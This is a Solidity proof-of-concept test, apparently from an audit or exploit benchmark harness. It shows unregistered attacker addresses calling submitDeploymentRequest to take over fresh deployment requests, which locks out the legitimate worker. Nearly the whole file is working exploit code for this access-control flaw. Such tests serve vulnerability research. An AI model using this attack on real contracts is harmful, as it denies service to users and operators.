// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    address internal constant USER = address(0x1234);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant ATTACKER1 = address(0xBEEF);
    address internal constant ATTACKER2 = address(0xCAFE);

    function _createRequest(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Legitimate worker registers a public key.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pidA = bytes32(uint256(0x1001));
        bytes32 pidB = bytes32(uint256(0x1002));
        bytes32 pidC = bytes32(uint256(0x1003));

        bytes32 reqA = _createRequest(USER, pidA);
        bytes32 reqB = _createRequest(USER, pidB);
        bytes32 reqC = _createRequest(USER, pidC);

        // Before attack: legitimate worker can claim a fresh request.
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest_worker", address(blueprint), _claimData(pidA, reqA));
        assertTrue(okBefore, "legitimate worker claim failed before attack");

        // Attack: unregistered EOAs claim fresh requests at scale.
        vm.prank(ATTACKER1);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(ATTACKER2);
        blueprint.submitDeploymentRequest(pidC, reqC);

        // After attack: legitimate worker cannot claim the attacked fresh request.
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest_worker", address(blueprint), _claimData(pidB, reqB));
        assertFalse(okAfter, "legitimate worker claim succeeded after attacker griefing");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, ATTACKER1, "attacker was not assigned as worker");
    }
}
